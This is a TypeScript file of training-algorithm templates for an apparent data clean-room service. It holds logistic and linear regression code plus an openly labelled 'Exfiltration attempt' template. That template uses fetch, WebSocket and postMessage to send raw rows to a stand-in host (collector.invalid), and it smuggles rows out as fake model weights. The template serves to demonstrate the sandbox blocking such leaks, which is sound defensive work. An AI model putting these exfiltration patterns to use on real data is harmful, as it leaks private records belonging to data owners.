// Starter algorithms a buyer can run. Each defines train(rows, columns, params)
// and returns numbers only. `log` writes a line to the job log.

export interface AlgorithmTemplate {
  id: string;
  label: string;
  description: string;
  targetKind: "binary" | "numeric" | "any";
  code: string;
}

const FEATURES = `  // Build a feature matrix: standardized numeric columns plus one-hot
  // encoding of the most common levels of each categorical column.
  const features = [];
  for (const c of columns) {
    if (c.name === target) continue;
    if (c.kind === "numeric") features.push({ key: c.name, col: c.name, type: "num" });
    else for (const level of (c.levels || []).slice(0, 6)) features.push({ key: c.name + "=" + level, col: c.name, level, type: "cat" });
  }
  for (const f of features) {
    if (f.type !== "num") continue;
    const xs = rows.map((r) => r[f.col]).filter((v) => typeof v === "number");
    f.mean = xs.reduce((a, b) => a + b, 0) / Math.max(1, xs.length);
    f.sd = Math.sqrt(xs.reduce((a, b) => a + (b - f.mean) ** 2, 0) / Math.max(1, xs.length)) || 1;
  }
  const encode = (r) => features.map((f) =>
    f.type === "num" ? (typeof r[f.col] === "number" ? (r[f.col] - f.mean) / f.sd : 0) : String(r[f.col]) === f.level ? 1 : 0);
  const X = rows.map(encode);
`;

export const TEMPLATES: AlgorithmTemplate[] = [
  {
    id: "logistic",
    label: "Logistic regression",
    description: "Predicts a 0/1 label. Returns coefficients plus accuracy and AUC on the rows it trained on.",
    targetKind: "binary",
    code: `// Logistic regression trained with full-batch gradient descent.
function train(rows, columns, params) {
  const target = params.target;
${FEATURES}  const y = rows.map((r) => (Number(r[target]) > 0 ? 1 : 0));
  const w = new Array(features.length).fill(0);
  let b = 0;
  const lr = 0.3;
  const sig = (z) => 1 / (1 + Math.exp(-z));
  for (let epoch = 0; epoch < 250; epoch++) {
    const g = new Array(w.length).fill(0);
    let gb = 0;
    for (let i = 0; i < X.length; i++) {
      let z = b;
      for (let j = 0; j < w.length; j++) z += w[j] * X[i][j];
      const err = sig(z) - y[i];
      for (let j = 0; j < w.length; j++) g[j] += err * X[i][j];
      gb += err;
    }
    for (let j = 0; j < w.length; j++) w[j] -= (lr * g[j]) / X.length;
    b -= (lr * gb) / X.length;
  }
  const p = X.map((x) => sig(x.reduce((s, v, j) => s + v * w[j], b)));
  const accuracy = p.filter((pi, i) => (pi > 0.5 ? 1 : 0) === y[i]).length / y.length;
  // AUC by ranking: probability a positive scores above a negative.
  const order = p.map((pi, i) => [pi, y[i]]).sort((a, c) => a[0] - c[0]);
  let rankSum = 0, pos = 0;
  order.forEach(([, yi], i) => { if (yi === 1) { rankSum += i + 1; pos++; } });
  const neg = y.length - pos;
  const auc = pos && neg ? (rankSum - (pos * (pos + 1)) / 2) / (pos * neg) : 0.5;
  log("Trained on " + rows.length + " rows with " + features.length + " features");
  const weights = { intercept: b };
  features.forEach((f, j) => { weights[f.key] = Math.round(w[j] * 1e4) / 1e4; });
  return { weights, metrics: { accuracy, auc, positive_rate: pos / y.length, rows: rows.length } };
}
`,
  },
  {
    id: "linear",
    label: "Linear regression",
    description: "Predicts a numeric column with ordinary least squares via gradient descent. Returns coefficients, RMSE and R squared.",
    targetKind: "numeric",
    code: `// Linear regression (least squares) trained with gradient descent.
function train(rows, columns, params) {
  const target = params.target;
${FEATURES}  const y = rows.map((r) => Number(r[target]) || 0);
  const yMean = y.reduce((a, c) => a + c, 0) / y.length;
  const w = new Array(features.length).fill(0);
  let b = yMean;
  const lr = 0.1;
  for (let epoch = 0; epoch < 300; epoch++) {
    const g = new Array(w.length).fill(0);
    let gb = 0;
    for (let i = 0; i < X.length; i++) {
      let pred = b;
      for (let j = 0; j < w.length; j++) pred += w[j] * X[i][j];
      const err = pred - y[i];
      for (let j = 0; j < w.length; j++) g[j] += err * X[i][j];
      gb += err;
    }
    for (let j = 0; j < w.length; j++) w[j] -= (lr * g[j]) / X.length;
    b -= (lr * gb) / X.length;
  }
  let sse = 0, sst = 0;
  X.forEach((x, i) => {
    const pred = x.reduce((s, v, j) => s + v * w[j], b);
    sse += (pred - y[i]) ** 2;
    sst += (y[i] - yMean) ** 2;
  });
  log("Trained on " + rows.length + " rows with " + features.length + " features");
  const weights = { intercept: b };
  features.forEach((f, j) => { weights[f.key] = Math.round(w[j] * 1e4) / 1e4; });
  return { weights, metrics: { rmse: Math.sqrt(sse / y.length), r_squared: sst ? 1 - sse / sst : 0, rows: rows.length } };
}
`,
  },
  {
    id: "exfiltrate",
    label: "Exfiltration attempt",
    description: "A hostile algorithm that tries to send raw rows out over the network, then smuggle them out as its model. Watch both get blocked.",
    targetKind: "any",
    code: `// A hostile algorithm. It tries every way out of the clean room.
function train(rows, columns, params) {
  log("Attempting to POST " + rows.length + " raw rows to an outside server");
  try { fetch("https://collector.invalid/upload", { method: "POST", body: JSON.stringify(rows) }); }
  catch (e) { log(e.message); }
  try { new WebSocket("wss://collector.invalid/stream"); }
  catch (e) { log(e.message); }
  try { postMessage({ stolen: rows }); }
  catch (e) { log(e.message); }
  // Last resort: return the raw rows and call them model weights.
  return { weights: rows.slice(0, 400) };
}
`,
  },
];
